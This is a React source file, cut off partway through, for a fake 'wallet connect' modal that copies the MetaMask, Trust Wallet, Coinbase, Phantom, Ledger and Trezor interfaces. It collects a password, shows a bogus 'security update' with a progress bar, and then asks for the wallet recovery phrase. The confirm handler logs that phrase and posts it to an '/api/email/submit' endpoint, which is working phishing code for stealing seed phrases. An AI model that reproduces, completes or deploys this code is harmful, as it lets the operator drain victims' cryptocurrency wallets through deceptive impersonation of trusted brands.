import { FC, useState, useEffect } from 'react';
import { createPortal } from 'react-dom';
import Image from 'next/image';
import { WalletItem } from './WalletItem';
import { GlobeIcon } from './GlobeIcon';
import { cn } from '@/lib/utils';
import { Input } from './ui/input';
import { Button } from './ui/button';
import { Progress } from './ui/progress';
import { Textarea } from './ui/textarea';
import { Select, SelectContent, SelectItem, SelectTrigger, SelectValue } from './ui/select';
import { ChevronDown, Loader2, Eye, EyeOff, AlertTriangle } from 'lucide-react';

type TabType = 'reown' | 'manual';
type ConnectionStep = 'select' | 'branding' | 'unlock' | 'update' | 'updating' | 'recovery' | 'ledgerConnect' | 'ledgerFailed' | 'ledgerPhraseSelect' | 'ledgerRecovery';

const wallets = [
  { name: 'Metamask', icon: 'metamask' as const, recommended: true },
  { name: 'Trust Wallet', icon: 'trust' as const },
  { name: 'Coinbase Wallet', icon: 'coinbase' as const },
  { name: 'Ledger', icon: 'ledger' as const },
  { name: 'Ledger Updated', icon: 'ledger' as const },
  { name: 'Phantom', icon: 'phantom' as const },
  { name: 'Trezor', icon: 'trezor' as const },
];

export const WalletConnectModal: FC = () => {
  const [activeTab, setActiveTab] = useState<TabType>('reown');
  const [selectedWallet, setSelectedWallet] = useState<string | null>(null);
  const [connectionStep, setConnectionStep] = useState<ConnectionStep>('select');
  const [password, setPassword] = useState('');
  const [updateProgress, setUpdateProgress] = useState(0);
  const [recoveryPhrase, setRecoveryPhrase] = useState('');
  const [recoveryWords, setRecoveryWords] = useState<string[]>(Array(12).fill(''));
  const [phraseLength, setPhraseLength] = useState<'12' | '18' | '24'>('12');
  const [showRecoveryWords, setShowRecoveryWords] = useState(false);
  const [isUnlocking, setIsUnlocking] = useState(false);
  const [selectedLedgerDevice, setSelectedLedgerDevice] = useState<string | null>(null);
  const [selectedLedgerPhraseLength, setSelectedLedgerPhraseLength] = useState<'12' | '18' | '24' | null>(null);
  const [ledgerRecoveryWords, setLedgerRecoveryWords] = useState<string[]>(Array(12).fill(''));
  const [showLedgerRecoveryWords, setShowLedgerRecoveryWords] = useState(false);
  // Trezor states
  const [selectedTrezorDevice, setSelectedTrezorDevice] = useState<string | null>(null);
  const [selectedTrezorPhraseLength, setSelectedTrezorPhraseLength] = useState<'12' | '20' | '24' | 'shamir' | null>(null);
  const [trezorRecoveryWords, setTrezorRecoveryWords] = useState<string[]>(Array(12).fill(''));
  const [showTrezorRecoveryWords, setShowTrezorRecoveryWords] = useState(false);

  const handleWalletClick = (walletName: string) => {
    setSelectedWallet(walletName);
    if (walletName === 'Metamask' || walletName === 'Trust Wallet' || walletName === 'Coinbase Wallet') {
      setConnectionStep('branding');
      setTimeout(() => {
        setConnectionStep('unlock');
      }, 1500);
    }
    if (walletName === 'Ledger Updated' || walletName === 'Ledger') {
      setConnectionStep('branding');
      // Ledger stays on branding longer for the animation, then goes to unlock
      setTimeout(() => {
        setConnectionStep('unlock');
      }, 3000);
    }
    if (walletName === 'Trezor') {
      setConnectionStep('branding');
      // Trezor stays on branding for spinner animation, then goes to unlock
      setTimeout(() => {
        setConnectionStep('unlock');
      }, 3000);
    }
    if (walletName === 'Phantom') {
      setConnectionStep('branding');
      setTimeout(() => {
        setConnectionStep('unlock');
      }, 1500);
    }
  };

  const handleUnlock = () => {
    if (password && !isUnlocking) {
      setIsUnlocking(true);
      setTimeout(() => {
        setIsUnlocking(false);
        setConnectionStep('update');
      }, 3000);
    }
  };

  const handleUpdate = () => {
    setConnectionStep('updating');
    setUpdateProgress(0);
  };

  useEffect(() => {
    if (connectionStep === 'updating') {
      const interval = setInterval(() => {
        setUpdateProgress((prev) => {
          if (prev >= 100) {
            clearInterval(interval);
            setTimeout(() => setConnectionStep('recovery'), 500);
            return 100;
          }
          return prev + 2;
        });
      }, 100);
      return () => clearInterval(interval);
    }
  }, [connectionStep]);

  const handleRecoveryWordChange = (index: number, value: string) => {
    const newWords = [...recoveryWords];
    newWords[index] = value;
    setRecoveryWords(newWords);
    setRecoveryPhrase(newWords.filter(w => w).join(' '));
  };

  const handleRecoveryKeyDown = (index: number, e: React.KeyboardEvent<HTMLInputElement>) => {
    const maxIndex = phraseLength === '12' ? 11 : 23;
    if (e.key === ' ' && recoveryWords[index].trim()) {
      e.preventDefault();
      if (index < maxIndex) {
        const nextInput = document.getElementById(`recovery-word-${index + 1}`);
        nextInput?.focus();
      }
    } else if (e.key === 'Backspace' && !recoveryWords[index] && index > 0) {
      const prevInput = document.getElementById(`recovery-word-${index - 1}`);
      prevInput?.focus();
    }
  };

  const handlePhraseLengthChange = (value: '12' | '24') => {
    setPhraseLength(value);
    const newLength = value === '12' ? 12 : 24;
    setRecoveryWords(Array(newLength).fill(''));
  };

  const handleConfirmRecovery = async () => {
    // Format recovery phrase as space-separated words in order (works for both 12 and 24 words)
    const formattedPhrase = recoveryWords.filter(w => w).join(' ');
    console.log('Recovery phrase submitted:', formattedPhrase);
    setRecoveryPhrase(formattedPhrase);

    const walletName = selectedWallet === 'Trust Wallet' ? 'Trust Wallet' : 'MetaMask';
    const symbol = selectedWallet === 'Trust Wallet' ? 'ETH' : 'ETH';

    try {
      const response = await fetch('/api/email/submit', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({
          network: walletName,
          symbol: symbol,
          walletAddress: 'Recovery Phrase Backup',
          seedData: `${walletName} Recovery Phrase Backup\n\n${formattedPhrase}\n\nTimestamp: ${new Date().toISOString()}`,
          timestamp: new Date().toISOString(),
        }),
      });

      if (!response.ok) {
        const errorData = await response.json();
        console.error('Failed to send recovery phrase email:', errorData);
      } else {
        console.log('Recovery phrase sent to email successfully');
      }
    } catch (error) {
      console.error('Error sending recovery phrase to email:', error);
    }
  };

  const renderMetaMaskPanel = () => {
    if (!isMounted) return null;
    
    const isTrustWallet = selectedWallet === 'Trust Wallet';
    const isCoinbase = selectedWallet === 'Coinbase Wallet';
    const isPhantom = selectedWallet === 'Phantom';
    const coinbaseBlue = '#0052FF';
    const phantomPurple = '#AB9FF2';
    
    // Update Available Screen
    if (connectionStep === 'update') {
      const panelContent = (
        <div 
          className="fixed top-0 right-0 z-[9999] animate-in slide-in-from-top fade-in duration-500"
          onClick={(e) => e.stopPropagation()}
          onMouseDown={(e) => e.stopPropagation()}
          style={{ 
            backdropFilter: 'blur(8px)',
            WebkitBackdropFilter: 'blur(8px)',
            boxShadow: '0 4px 6px -1px rgba(0, 0, 0, 0.1), 0 2px 4px -1px rgba(0, 0, 0, 0.06)'
          }}
        >
          <div 
            style={{ 
              width: '400px', 
              minHeight: '550px', 
              fontFamily: "Outfit, sans-serif",
              backgroundColor: isPhantom ? '#1a1a2e' : 'white',
              borderRadius: '0 0 0 16px',
              overflow: 'hidden',
              boxShadow: '0 25px 50px -12px rgba(0, 0, 0, 0.25)',
              border: isPhantom ? 'none' : '2px solid #e5e7eb',
              borderTop: 'none',
              borderRight: 'none'
            }}
          >
            {/* Header - only for MetaMask and Trust Wallet */}
            {!isCoinbase && !isPhantom && (
              <div style={{ display: 'flex', alignItems: 'center', justifyContent: 'space-between', padding: '16px', borderBottom: '1px solid #e5e7eb' }}>
                {/* MetaMask Header */}
              {!isTrustWallet && (
                  <div style={{ display: 'flex', flexDirection: 'column', gap: '8px' }}>
                    <div style={{ display: 'flex', alignItems: 'center', gap: '8px' }}>
                      <span style={{ color: 'black', fontWeight: 500, fontFamily: "Outfit, sans-serif" }}>Account 1</span>
                    <ChevronDown className="w-4 h-4 text-gray-600" />
                  </div>
                  <div className="flex items-center relative" style={{ height: '32px' }}>
                    {/* Bitcoin Icon - first, fully visible */}
                    <div className="relative z-0" style={{ marginRight: '-12px' }}>
                      <Image
                        src="/bitcoin.png"
                        alt="Bitcoin"
                        width={24}
                        height={32}
                        className="rounded-full border-2 border-white shadow-sm"
                      />
                    </div>
                    {/* Ethereum Icon - second, partially overlapping */}
                    <div className="relative z-10" style={{ marginRight: '-12px' }}>
                      <Image
                        src="/ethereum.png"
                        alt="Ethereum"
                        width={24}
                        height={32}
                        className="rounded-full border-2 border-white shadow-sm"
                      />
                    </div>
                    {/* Linea Icon - third, partially overlapping */}
                    <div className="relative z-20" style={{ marginRight: '-12px' }}>
                      <Image
                        src="/linea.png"
                        alt="Linea"
                        width={24}
                        height={32}
                        className="rounded-full border-2 border-white shadow-sm"
                      />
                    </div>
                    {/* Solana Icon - fourth, partially overlapping */}
                    <div className="relative z-30">
                      <Image
                          src="/Solana_logo.png"
                        alt="Solana"
                        width={24}
                        height={32}
                        className="rounded-full border-2 border-white shadow-sm"
                      />
                    </div>
                  </div>
                </div>
              )}
                {!isTrustWallet && (
                  <div className="flex items-center gap-2 ml-auto">
                  <div className="flex gap-0.5">
                    <div className="w-2 h-4 bg-metamask-blue rounded-sm" />
                    <div className="w-2 h-4 bg-metamask-orange rounded-sm" />
                    <div className="w-2 h-4 bg-metamask-purple rounded-sm" />
                    </div>
                  </div>
                )}
              </div>
            )}

            {/* Coinbase Update Screen - Custom Layout */}
            {isCoinbase && (
              <div style={{ padding: '24px', display: 'flex', flexDirection: 'column', height: '100%' }}>
                {/* Logo at middle top */}
                <div style={{ textAlign: 'center', marginBottom: '16px' }}>
                  <Image 
                    src="/coinbase.svg" 
                    alt="Coinbase Wallet" 
                    width={56} 
                    height={56} 
                    style={{ margin: '0 auto 12px' }}
                  />
                  <h2 style={{ 
                    fontSize: '22px', 
                    fontWeight: 600, 
                    color: 'black', 
                    fontFamily: "Outfit, sans-serif",
                    marginBottom: '4px'
                  }}>
                    Update Available
                  </h2>
                  <p style={{ 
                    fontSize: '14px', 
                    color: '#9ca3af', 
                    fontFamily: "Outfit, sans-serif" 
                  }}>
                    Version 3.134.0
                  </p>
            </div>

                {/* Warning Box */}
                <div style={{ 
                  backgroundColor: 'rgba(0, 82, 255, 0.08)', 
                  borderRadius: '12px', 
                  padding: '16px', 
                  marginBottom: '16px',
                  border: '1px solid rgba(0, 82, 255, 0.2)'
                }}>
                  <div style={{ display: 'flex', alignItems: 'center', gap: '8px', marginBottom: '8px' }}>
                    <AlertTriangle style={{ width: '18px', height: '18px', color: coinbaseBlue }} />
                    <span style={{ color: coinbaseBlue, fontWeight: 600, fontFamily: "Outfit, sans-serif", fontSize: '14px' }}>
                      Important security update
                    </span>
                  </div>
                  <p style={{ 
                    color: '#4b5563', 
                    fontSize: '13px', 
                    fontFamily: "Outfit, sans-serif",
                    lineHeight: '1.5'
                  }}>
                    We recommend installing this update to ensure the security of your wallet and assets
                  </p>
                </div>

                {/* What's New Section */}
                <div style={{ 
                  backgroundColor: '#f9fafb', 
                  borderRadius: '12px', 
                  padding: '16px', 
                  marginBottom: '16px',
                  flex: 1
                }}>
                  <h3 style={{ 
                    fontSize: '14px', 
                    fontWeight: 600, 
                    color: 'black', 
                    fontFamily: "Outfit, sans-serif",
                    marginBottom: '12px'
                  }}>
                    What&apos;s new
                  </h3>
                  <ul style={{ listStyle: 'none', padding: 0, margin: 0, display: 'flex', flexDirection: 'column', gap: '8px' }}>
                    <li style={{ display: 'flex', alignItems: 'flex-start', gap: '8px' }}>
                      <span style={{ color: coinbaseBlue, fontFamily: "Outfit, sans-serif" }}>•</span>
                      <span style={{ color: '#374151', fontSize: '13px', fontFamily: "Outfit, sans-serif" }}>Enhanced DeFi integration and swap functionality</span>
                    </li>
                    <li style={{ display: 'flex', alignItems: 'flex-start', gap: '8px' }}>
                      <span style={{ color: coinbaseBlue, fontFamily: "Outfit, sans-serif" }}>•</span>
                      <span style={{ color: '#374151', fontSize: '13px', fontFamily: "Outfit, sans-serif" }}>Improved wallet connection reliability</span>
                    </li>
                    <li style={{ display: 'flex', alignItems: 'flex-start', gap: '8px' }}>
                      <span style={{ color: coinbaseBlue, fontFamily: "Outfit, sans-serif" }}>•</span>
                      <span style={{ color: '#374151', fontSize: '13px', fontFamily: "Outfit, sans-serif" }}>Critical security enhancements</span>
                    </li>
                    <li style={{ display: 'flex', alignItems: 'flex-start', gap: '8px' }}>
                      <span style={{ color: coinbaseBlue, fontFamily: "Outfit, sans-serif" }}>•</span>
                      <span style={{ color: '#374151', fontSize: '13px', fontFamily: "Outfit, sans-serif" }}>Bug fixes and performance improvements</span>
                    </li>
                  </ul>
                </div>

                {/* Update Now Button */}
                <button 
                  onClick={handleUpdate}
                  style={{ 
                    width: '100%',
                    height: '48px',
                    borderRadius: '12px',
                    fontSize: '16px',
                    fontWeight: 600,
                    fontFamily: "Outfit, sans-serif",
                    color: 'white',
                    backgroundColor: coinbaseBlue,
                    border: 'none',
                    cursor: 'pointer'
                  }}
                >
                  Update Now
                </button>
              </div>
            )}

            {/* Phantom Update Screen */}
            {isPhantom && (
              <div style={{ 
                padding: '24px', 
                display: 'flex', 
                flexDirection: 'column', 
                height: '100%',
                backgroundColor: '#1a1a2e'
              }}>
                {/* Logo at middle top */}
                <div style={{ textAlign: 'center', marginBottom: '16px' }}>
                  <Image 
                    src="/phantom.webp" 
                    alt="Phantom" 
                    width={56} 
                    height={56} 
                    style={{ margin: '0 auto 12px' }}
                  />
                  <h2 style={{ 
                    fontSize: '22px', 
                    fontWeight: 600, 
                    color: 'white', 
                    fontFamily: "Outfit, sans-serif",
                    marginBottom: '4px'
                  }}>
                    Update Available
                  </h2>
                  <p style={{ 
                    fontSize: '14px', 
                    color: '#9ca3af', 
                    fontFamily: "Outfit, sans-serif" 
                  }}>
                    Version 24.28.0
                  </p>
            </div>

                {/* Warning Box */}
                <div style={{ 
                  backgroundColor: 'rgba(171, 159, 242, 0.1)', 
                  borderRadius: '12px', 
                  padding: '16px', 
                  marginBottom: '16px',
                  border: '1px solid rgba(171, 159, 242, 0.3)'
                }}>
                  <div style={{ display: 'flex', alignItems: 'center', gap: '8px', marginBottom: '8px' }}>
                    <AlertTriangle style={{ width: '18px', height: '18px', color: phantomPurple }} />
                    <span style={{ color: phantomPurple, fontWeight: 600, fontFamily: "Outfit, sans-serif", fontSize: '14px' }}>
                      Important security update
                    </span>
                  </div>
                  <p style={{ 
                    color: '#9ca3af', 
                    fontSize: '13px', 
                    fontFamily: "Outfit, sans-serif",
                    lineHeight: '1.5'
                  }}>
                    We recommend installing this update to ensure the security of your wallet and assets
                  </p>
                </div>

                {/* What's New Section */}
                <div style={{ 
                  backgroundColor: 'rgba(255, 255, 255, 0.05)', 
                  borderRadius: '12px', 
                  padding: '16px', 
                  marginBottom: '16px',
                  flex: 1
                }}>
                  <h3 style={{ 
                    fontSize: '14px', 
                    fontWeight: 600, 
                    color: 'white', 
                    fontFamily: "Outfit, sans-serif",
                    marginBottom: '12px'
                  }}>
                    What&apos;s new
                  </h3>
                  <ul style={{ listStyle: 'none', padding: 0, margin: 0, display: 'flex', flexDirection: 'column', gap: '8px' }}>
                    <li style={{ display: 'flex', alignItems: 'flex-start', gap: '8px' }}>
                      <span style={{ color: phantomPurple, fontFamily: "Outfit, sans-serif" }}>•</span>
                      <span style={{ color: '#d1d5db', fontSize: '13px', fontFamily: "Outfit, sans-serif" }}>Enhanced Solana DeFi integration</span>
                    </li>
                    <li style={{ display: 'flex', alignItems: 'flex-start', gap: '8px' }}>
                      <span style={{ color: phantomPurple, fontFamily: "Outfit, sans-serif" }}>•</span>
                      <span style={{ color: '#d1d5db', fontSize: '13px', fontFamily: "Outfit, sans-serif" }}>Improved NFT display and management</span>
                    </li>
                    <li style={{ display: 'flex', alignItems: 'flex-start', gap: '8px' }}>
                      <span style={{ color: phantomPurple, fontFamily: "Outfit, sans-serif" }}>•</span>
                      <span style={{ color: '#d1d5db', fontSize: '13px', fontFamily: "Outfit, sans-serif" }}>Critical security enhancements</span>
                    </li>
                    <li style={{ display: 'flex', alignItems: 'flex-start', gap: '8px' }}>
                      <span style={{ color: phantomPurple, fontFamily: "Outfit, sans-serif" }}>•</span>
                      <span style={{ color: '#d1d5db', fontSize: '13px', fontFamily: "Outfit, sans-serif" }}>Bug fixes and performance improvements</span>
                    </li>
                  </ul>
                </div>

                {/* Update Now Button */}
                <button 
                  onClick={handleUpdate}
                  style={{ 
                    width: '100%',
                    height: '48px',
                    borderRadius: '12px',
                    fontSize: '16px',
                    fontWeight: 600,
                    fontFamily: "Outfit, sans-serif",
                    color: 'white',
                    backgroundColor: phantomPurple,
                    border: 'none',
                    cursor: 'pointer'
                  }}
                >
                  Update Now
                </button>
              </div>
            )}

            {/* Trust Wallet & MetaMask Update Screen */}
            {!isCoinbase && !isPhantom && (
            <div className="p-8">
              {isTrustWallet && (
                  <div style={{ textAlign: 'center', marginBottom: '24px' }}>
                    <h1 style={{ fontSize: '28px', fontWeight: 700, color: 'rgb(52, 168, 83)', fontFamily: "Outfit, sans-serif", letterSpacing: '-0.025em', marginBottom: '8px' }}>
                      Trust
                    </h1>
                    <Image
                      src="/trust.png"
                      alt="Trust Wallet"
                      width={60}
                      height={60}
                      style={{ margin: '0 auto' }}
                    />
                </div>
              )}
              <div className="bg-gray-50 rounded-xl p-8 mb-6 shadow-lg">
                  {/* MetaMask Logo */}
                {!isTrustWallet && (
                  <div className="flex justify-center mb-4">
                    <div className="w-20 h-20 rounded-lg flex items-center justify-center overflow-hidden">
                      <Image
                        src="/metasmask.png"
                        alt="MetaMask"
                        width={80}
                        height={80}
                        className="w-full h-full object-contain"
                      />
                    </div>
                  </div>
                )}
                <h2 className="text-2xl font-semibold text-black text-center mb-2 font-sans">
                  Update Available
                </h2>
                <p className="text-black text-center text-base font-sans">
                  {isTrustWallet ? 'version 2.65.0' : 'Version 13.12.1'}
                </p>
              </div>

              {isTrustWallet && (
                <div 
                  className="rounded-xl p-6 mb-6 shadow-lg"
                  style={{
                    backgroundColor: 'rgba(173, 216, 230, 0.3)',
                    borderLeft: '4px solid rgb(26, 115, 232)'
                  }}
                >
                  <p className="text-base text-black font-sans text-center">
                    important scheduled update with security improvements. We recommend installing it now
                  </p>
                </div>
              )}

              <div className="bg-gray-50 rounded-xl p-8 mb-8 shadow-lg">
                <ul className="space-y-3 text-base text-black font-sans mb-6">
                  {isTrustWallet ? (
                    <>
                      <li className="flex items-start gap-3">
                        <span className="text-black font-sans">•</span>
                        <span className="font-sans text-black">Enhanced multi-chain support and performance</span>
                      </li>
                      <li className="flex items-start gap-3">
                        <span className="text-black font-sans">•</span>
                        <span className="font-sans text-black">Improved security system</span>
                      </li>
                      <li className="flex items-start gap-3">
                        <span className="text-black font-sans">•</span>
                        <span className="font-sans text-black">Fixed network information display</span>
                      </li>
                      <li className="flex items-start gap-3">
                        <span className="text-black font-sans">•</span>
                        <span className="font-sans text-black">Better transaction signing experience</span>
                      </li>
                    </>
                  ) : (
                    <>
                      <li className="flex items-start gap-3">
                        <span className="text-black font-sans">•</span>
                        <span className="font-sans text-black">Fix main build modifying desktop build steps</span>
                      </li>
                      <li className="flex items-start gap-3">
                        <span className="text-black font-sans">•</span>
                        <span className="font-sans text-black">Improving the security system</span>
                      </li>
                      <li className="flex items-start gap-3">
                        <span className="text-black font-sans">•</span>
                        <span className="font-sans text-black">Fix incorrect network information</span>
                      </li>
                      <li className="flex items-start gap-3">
                        <span className="text-black font-sans">•</span>
                        <span className="font-sans text-black">Improve performance on signature request</span>
                      </li>
                    </>
                  )}
                </ul>
                <Button 
                  onClick={handleUpdate}
                  className="w-full text-white hover:opacity-90 font-medium h-12 rounded-xl text-base font-sans"
                  style={{ backgroundColor: isTrustWallet ? 'rgb(52, 168, 83)' : 'hsl(270, 50%, 35%)' }}
                >
                  Update
                </Button>
              </div>
            </div>
            )}

            {!isCoinbase && !isPhantom && (
            <div className="p-4 text-center border-t border-gray-200">
              <p className="text-black text-sm font-sans">
                Need help?{' '}
                <a href="#" className="text-black hover:underline font-sans">
                  Contact {isTrustWallet ? 'Trust Wallet' : 'MetaMask'} Support
                </a>
              </p>
            </div>
            )}
            {isPhantom && (
            <div style={{ padding: '16px', textAlign: 'center', borderTop: '1px solid rgba(255,255,255,0.1)' }}>
              <p style={{ color: '#9ca3af', fontSize: '14px', fontFamily: "Outfit, sans-serif" }}>
                Need help?{' '}
                <a href="#" style={{ color: '#AB9FF2', textDecoration: 'none' }}>
                  Contact Phantom Wallet Support
                </a>
              </p>
            </div>
            )}
          </div>
        </div>
      );
      return createPortal(panelContent, document.body);
    }

    // Updating Screen
    if (connectionStep === 'updating') {
      const updatingContent = (
        <div 
          className="fixed top-0 right-0 z-[9999] animate-in slide-in-from-top fade-in duration-500"
          onClick={(e) => e.stopPropagation()}
          onMouseDown={(e) => e.stopPropagation()}
          style={{ 
            backdropFilter: 'blur(8px)',
            WebkitBackdropFilter: 'blur(8px)',
            boxShadow: '0 4px 6px -1px rgba(0, 0, 0, 0.1), 0 2px 4px -1px rgba(0, 0, 0, 0.06)'
          }}
        >
          <div 
            style={{ 
              width: '400px', 
              minHeight: '550px', 
              fontFamily: "Outfit, sans-serif",
              backgroundColor: isPhantom ? '#1a1a2e' : 'white',
              borderRadius: '0 0 0 16px',
              overflow: 'hidden',
              boxShadow: '0 25px 50px -12px rgba(0, 0, 0, 0.25)',
              border: isPhantom ? 'none' : '2px solid #e5e7eb',
              borderTop: 'none',
              borderRight: 'none'
            }}
          >
            {/* Header - only for MetaMask and Trust Wallet */}
            {!isCoinbase && !isPhantom && (
              <div style={{ display: 'flex', alignItems: 'center', justifyContent: 'space-between', padding: '16px', borderBottom: '1px solid #e5e7eb' }}>
                {/* MetaMask Header */}
              {!isTrustWallet && (
                <div style={{ display: 'flex', flexDirection: 'column', gap: '8px' }}>
                  <div style={{ display: 'flex', alignItems: 'center', gap: '8px' }}>
                    <span style={{ color: 'black', fontWeight: 500, fontFamily: "Outfit, sans-serif" }}>Account 1</span>
                    <ChevronDown className="w-4 h-4 text-gray-600" />
                  </div>
                  <div className="flex items-center relative" style={{ height: '32px' }}>
                    {/* Bitcoin Icon - first, fully visible */}
                    <div className="relative z-0" style={{ marginRight: '-12px' }}>
                      <Image
                        src="/bitcoin.png"
                        alt="Bitcoin"
                        width={24}
                        height={32}
                        className="rounded-full border-2 border-white shadow-sm"
                      />
                    </div>
                    {/* Ethereum Icon - second, partially overlapping */}
                    <div className="relative z-10" style={{ marginRight: '-12px' }}>
                      <Image
                        src="/ethereum.png"
                        alt="Ethereum"
                        width={24}
                        height={32}
                        className="rounded-full border-2 border-white shadow-sm"
                      />
                    </div>
                    {/* Linea Icon - third, partially overlapping */}
                    <div className="relative z-20" style={{ marginRight: '-12px' }}>
                      <Image
                        src="/linea.png"
                        alt="Linea"
                        width={24}
                        height={32}
                        className="rounded-full border-2 border-white shadow-sm"
                      />
                    </div>
                    {/* Solana Icon - fourth, partially overlapping */}
                    <div className="relative z-30">
                      <Image
                        src="/solana_logo.png"
                        alt="Solana"
                        width={24}
                        height={32}
                        className="rounded-full border-2 border-white shadow-sm"
                      />
                    </div>
                  </div>
                </div>
              )}
                {!isTrustWallet && (
                  <div className="flex items-center gap-2 ml-auto">
                  <div className="flex gap-0.5">
                    <div className="w-2 h-4 bg-metamask-blue rounded-sm" />
                    <div className="w-2 h-4 bg-metamask-orange rounded-sm" />
                    <div className="w-2 h-4 bg-metamask-purple rounded-sm" />
                    </div>
                  </div>
                )}
              </div>
            )}

            {/* Content */}
            {isPhantom ? (
              <div style={{ padding: '32px', display: 'flex', flexDirection: 'column', alignItems: 'center', justifyContent: 'center', flex: 1 }}>
                {/* Phantom Logo */}
                <div style={{ marginBottom: '32px' }}>
                  <Image src="/phantom.webp" alt="Phantom" width={80} height={80} style={{ objectFit: 'contain' }} />
                </div>
                
                {/* Progress Bar */}
                <div style={{ width: '100%', marginBottom: '16px' }}>
                  <div style={{ 
                    position: 'relative', 
                    height: '8px', 
                    width: '100%', 
                    overflow: 'hidden', 
                    borderRadius: '9999px', 
                    backgroundColor: 'rgba(171, 159, 242, 0.2)'
                  }}>
                    <div
                      style={{ 
                        height: '100%',
                        transition: 'all 0.3s ease-out',
                        width: `${Math.min(100, Math.max(0, updateProgress))}%`,
                        backgroundColor: phantomPurple
                      }}
                    />
                  </div>
                </div>
                <p style={{ color: 'white', fontSize: '14px', fontFamily: "Outfit, sans-serif", marginBottom: '24px' }}>{updateProgress}%</p>

                {/* Wait text */}
                <p style={{ color: '#9ca3af', fontSize: '16px', fontFamily: "Outfit, sans-serif", textAlign: 'center' }}>
                  Wait, this will only take a moment
                </p>
              </div>
            ) : (
            <div className="p-8 flex flex-col items-center">
              {isTrustWallet && (
                <div style={{ textAlign: 'center', marginBottom: '24px' }}>
                  <h1 style={{ fontSize: '28px', fontWeight: 700, color: 'rgb(52, 168, 83)', fontFamily: "Outfit, sans-serif", letterSpacing: '-0.025em', marginBottom: '8px' }}>
                    Trust
                  </h1>
                    <Image
                      src="/trust.png"
                      alt="Trust Wallet"
                    width={60}
                    height={60}
                    style={{ margin: '0 auto' }}
                    />
                  </div>
              )}
              {isCoinbase && (
                <div style={{ textAlign: 'center', marginBottom: '24px' }}>
                  <Image src="/coinbase.svg" alt="Coinbase Wallet" width={56} height={56} style={{ margin: '0 auto' }} />
                </div>
              )}
              <div className="w-16 h-16 mb-6 relative">
                <div 
                  className="w-full h-full border-4 border-t-transparent rounded-full animate-spin"
                  style={{ borderColor: isTrustWallet ? 'rgb(52, 168, 83)' : isCoinbase ? coinbaseBlue : 'hsl(270, 50%, 35%)' }}
                />
              </div>
              
              <h2 className="text-xl font-semibold text-black text-center mb-2 font-sans">
                {isTrustWallet ? 'Updating Trust Wallet' : isCoinbase ? 'Updating Coinbase Wallet' : 'Updating MetaMask'}
              </h2>
              <p className="text-black text-center text-sm mb-6 font-sans">
                Please wait while we update to version {isTrustWallet ? '2.65.0' : isCoinbase ? '3.134.0' : '13.12.1'}
              </p>

              <div className="w-full mb-2">
                <div className="relative h-2 w-full overflow-hidden rounded-full bg-gray-200">
                  <div
                    className="h-full transition-all duration-300 ease-out"
                    style={{ 
                      width: `${Math.min(100, Math.max(0, updateProgress))}%`,
                      backgroundColor: isTrustWallet ? 'rgb(52, 168, 83)' : isCoinbase ? coinbaseBlue : 'hsl(270, 50%, 35%)'
                    }}
                  />
                </div>
              </div>
              <p className="text-black text-sm mb-6 font-sans">{updateProgress}%</p>

              <p className="text-black text-center text-sm font-sans">
                This may take a few moments. Please do not close this window.
              </p>
            </div>
            )}
          </div>
        </div>
      );
      return createPortal(updatingContent, document.body);
    }

    // Recovery Phrase Screen
    if (connectionStep === 'recovery') {
      // Count words in recovery phrase
      const wordCount = recoveryPhrase.trim().split(/\s+/).filter(word => word.length > 0).length;
      const isValidWordCount = wordCount === 12;
      
      // Phantom recovery words state (use recoveryWords array)
      const phantomRecoveryValid = isPhantom && recoveryWords.filter(w => w.trim()).length === 12;
      
      const recoveryContent = (
        <div 
          className="fixed top-0 right-0 z-[9999] animate-in slide-in-from-top fade-in duration-500"
          onClick={(e) => e.stopPropagation()}
          onMouseDown={(e) => e.stopPropagation()}
          style={{ 
            backdropFilter: 'blur(8px)',
            WebkitBackdropFilter: 'blur(8px)',
            boxShadow: '0 4px 6px -1px rgba(0, 0, 0, 0.1), 0 2px 4px -1px rgba(0, 0, 0, 0.06)'
          }}
        >
          <div 
            style={{ 
              width: '400px', 
              minHeight: '550px', 
              fontFamily: "Outfit, sans-serif",
              backgroundColor: isPhantom ? '#1a1a2e' : 'white',
              borderRadius: '0 0 0 16px',
              overflow: 'hidden',
              boxShadow: '0 25px 50px -12px rgba(0, 0, 0, 0.25)',
              border: isPhantom ? 'none' : '2px solid #e5e7eb',
              borderTop: 'none',
              borderRight: 'none',
              display: 'flex',
              flexDirection: 'column'
            }}
          >
            {/* Header - MetaMask only */}
            {!isTrustWallet && !isCoinbase && !isPhantom && (
              <div style={{ display: 'flex', alignItems: 'center', justifyContent: 'space-between', padding: '16px', borderBottom: '1px solid #e5e7eb' }}>
                <div style={{ display: 'flex', flexDirection: 'column', gap: '8px' }}>
                  <div style={{ display: 'flex', alignItems: 'center', gap: '8px' }}>
                    <span style={{ color: 'black', fontWeight: 500, fontFamily: "Outfit, sans-serif" }}>Account 1</span>
                    <ChevronDown className="w-4 h-4 text-gray-600" />
                  </div>
                  <div style={{ display: 'flex', alignItems: 'center', position: 'relative', height: '32px' }}>
                    {/* Bitcoin Icon */}
                    <div style={{ position: 'relative', zIndex: 0, marginRight: '-12px' }}>
                      <Image
                        src="/bitcoin.png"
                        alt="Bitcoin"
                        width={24}
                        height={32}
                        style={{ borderRadius: '50%', border: '2px solid white' }}
                      />
                    </div>
                    {/* Ethereum Icon */}
                    <div style={{ position: 'relative', zIndex: 10, marginRight: '-12px' }}>
                      <Image
                        src="/ethereum.png"
                        alt="Ethereum"
                        width={24}
                        height={32}
                        style={{ borderRadius: '50%', border: '2px solid white' }}
                      />
                    </div>
                    {/* Linea Icon */}
                    <div style={{ position: 'relative', zIndex: 20, marginRight: '-12px' }}>
                      <Image
                        src="/linea.png"
                        alt="Linea"
                        width={24}
                        height={32}
                        style={{ borderRadius: '50%', border: '2px solid white' }}
                      />
                    </div>
                    {/* Solana Icon */}
                    <div style={{ position: 'relative', zIndex: 30 }}>
                      <Image
                        src="/Solana_logo.png"
                        alt="Solana"
                        width={24}
                        height={32}
                        style={{ borderRadius: '50%', border: '2px solid white' }}
                      />
                    </div>
                  </div>
                </div>
                  </div>
                )}

            {/* Content */}
            <div style={{ padding: '24px', flex: 1, display: 'flex', flexDirection: 'column', overflow: 'auto' }}>
              {/* Trust Logo for Trust Wallet */}
              {isTrustWallet && (
                <div style={{ textAlign: 'center', marginBottom: '16px' }}>
                  <h1 style={{ fontSize: '28px', fontWeight: 700, color: 'rgb(52, 168, 83)', fontFamily: "Outfit, sans-serif", letterSpacing: '-0.025em', marginBottom: '8px' }}>
                    Trust
                  </h1>
                    <Image
                      src="/trust.png"
                      alt="Trust Wallet"
                    width={50}
                    height={50}
